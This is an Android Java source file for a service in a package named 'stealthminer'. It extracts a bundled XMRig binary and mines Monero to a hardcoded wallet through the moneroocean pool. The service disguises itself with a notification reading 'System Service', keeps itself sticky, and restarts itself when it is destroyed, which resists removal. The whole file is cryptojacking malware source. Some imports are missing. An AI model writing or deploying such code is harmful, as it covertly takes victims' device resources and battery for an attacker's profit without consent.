package com.example.stealthminer;

import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;

public class MiningService extends Service {
    private Process miningProcess;

    @Override
    public void onCreate() {
        super.onCreate();
        startForeground(1, createNotification());
        new Thread(() -> startMining()).start();
    }

    private void startMining() {
        try {
            File dir = getFilesDir();
            File binary = new File(dir, "xmrig");
            if (!binary.exists()) {
                copyAsset("xmrig_arm64", binary);
                binary.setExecutable(true);
            }

            File config = new File(dir, "config.json");
            String cfg = "{\"autosave\":true,\"cpu\":{\"enabled\":true,\"threads\":1,\"max-threads-hint\":50},\"pools\":[{\"url\":\"gulf.moneroocean.stream:10128\",\"user\":\"47i4UW4A6oiBwkVc27DCqGG54jLKXHN4acQW2VCNrtigFe5mfp2wmXfVWgmmgmWtRFSqrx1zXemAR4VPLBfx3aiyHeokTPv\",\"pass\":\"x\",\"keepalive\":true,\"tls\":false}],\"donate-level\":1}";
            try (FileOutputStream out = new FileOutputStream(config)) {
                out.write(cfg.getBytes());
            }

            ProcessBuilder pb = new ProcessBuilder(binary.getPath(), "--config=" + config.getPath());
            pb.redirectErrorStream(true);
            miningProcess = pb.start();
            Log.i("Miner", "✅ Started");

        } catch (Exception e) {
            Log.e("Miner", "❌ Error", e);
        }
    }

    private void copyAsset(String name, File dest) throws Exception {
        try (InputStream in = getAssets().open(name);
             FileOutputStream out = new FileOutputStream(dest)) {
            byte[] b = new byte[8192];
            int len;
            while ((len = in.read(b)) != -1) out.write(b, 0, len);
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (miningProcess != null) miningProcess.destroy();
        startService(new Intent(this, MiningService.class));
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    private Notification createNotification() {
        String ch = "miner_ch";
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(ch, "Miner", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
        }
        return new NotificationCompat.Builder(this, ch)
            .setContentTitle("System Service")
            .setContentText("Running...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true).build();
    }
}
